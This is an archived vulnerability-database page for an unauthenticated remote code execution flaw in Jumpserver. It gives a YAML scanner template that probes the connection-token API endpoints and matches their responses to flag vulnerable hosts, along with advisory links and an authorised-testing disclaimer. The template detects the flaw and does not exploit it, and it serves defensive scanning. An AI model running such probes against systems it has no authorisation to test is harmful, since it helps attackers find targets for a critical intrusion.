---
title: 'jumpserver-unauth-rce: Jumpserver Unauth RCE'
cve: ''
severity: 高危
type: ''
vendor: fit2cloud
product: Jumpserver
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jumpserver-unauth-rce.yaml
biupoc_url: https://poc.biu.life/ti/IXo5UN8Nk660sCXXwUnvICgc7AE4h-IxJEjemuNPECt4gUdQampmWCrB_2S7I37UmSNoiF27CnzK
references:
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/jumpserver-unauth-rce.yml
- https://github.com/jumpserver/jumpserver/security/advisories/GHSA-3wgp-q8m7-v33v
- https://nvd.nist.gov/vuln/detail/CVE-2024-40629
- https://www.sonarsource.com/blog/diving-into-jumpserver-attackers-gateway-to-internal-networks-1-2
- https://www.sonarsource.com/blog/diving-into-jumpserver-attackers-gateway-to-internal-networks-2-2
- https://github.com/jumpserver/jumpserver/security/advisories/GHSA-qx8h-rx2j-j5wc
- https://sites.google.com/site/zhiniangpeng/blogs/Jumpserver
- https://dayzerosec.com/vulns/2024/02/05/jumpserver-preauth-rce-exploit-chain.html
- https://github.com/tarihub/blackjump
- https://cybersecuritynews.com/jumpserver-vulnerabilities-let-attacker-bypass-authentication/
---

# jumpserver-unauth-rce: Jumpserver Unauth RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IXo5UN8Nk660sCXXwUnvICgc7AE4h-IxJEjemuNPECt4gUdQampmWCrB_2S7I37UmSNoiF27CnzK) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jumpserver
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jumpserver 未授权RCE漏洞

## PoC

```yaml
id: jumpserver-unauth-rce

info:
  name: Jumpserver Unauth RCE
  author: mvhz81
  severity: critical
  verified: true
  description: |-
    Jumpserver 未授权RCE漏洞
  tags: jumpserver,rce
  created: 2024/02/29

set:
  r1: randomLowercase(5)
rules:
  authentication0:
    request:
      method: GET
      path: /api/v1/authentication/connection-token/
    expression: response.status == 401 && response.content_type.contains("application/json") && response.body.bcontains(b"not_authenticated")
  authentication1:
    request:
      method: GET
      path: /api/v1/authentication/connection-token/?user-only={{r1}}
    expression: response.status == 404 && response.content_type.contains("application/json") && response.body.bcontains(b"\"\"")
  users0:
    request:
      method: GET
      path: /api/v1/users/connection-token/
    expression: response.status == 401 && response.content_type.contains("application/json") && response.body.bcontains(b"not_authenticated")
  users1:
    request:
      method: GET
      path: /api/v1/users/connection-token/?user-only={{r1}}
    expression: response.status == 404 && response.content_type.contains("application/json") && response.body.bcontains(b"\"\"")
expression: users0() && users1() || authentication0() && authentication1()
```

独立文件：[`pocs/2025/2025_jumpserver-unauth-rce-jumpserver-unauth-rce.yaml`](../../pocs/2025/2025_jumpserver-unauth-rce-jumpserver-unauth-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jumpserver-unauth-rce.yaml
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/jumpserver-unauth-rce.yml
- https://github.com/jumpserver/jumpserver/security/advisories/GHSA-3wgp-q8m7-v33v
- https://nvd.nist.gov/vuln/detail/CVE-2024-40629
- https://www.sonarsource.com/blog/diving-into-jumpserver-attackers-gateway-to-internal-networks-1-2
- https://www.sonarsource.com/blog/diving-into-jumpserver-attackers-gateway-to-internal-networks-2-2
- https://github.com/jumpserver/jumpserver/security/advisories/GHSA-qx8h-rx2j-j5wc
- https://sites.google.com/site/zhiniangpeng/blogs/Jumpserver
- https://dayzerosec.com/vulns/2024/02/05/jumpserver-preauth-rce-exploit-chain.html
- https://github.com/tarihub/blackjump
- https://cybersecuritynews.com/jumpserver-vulnerabilities-let-attacker-bypass-authentication/
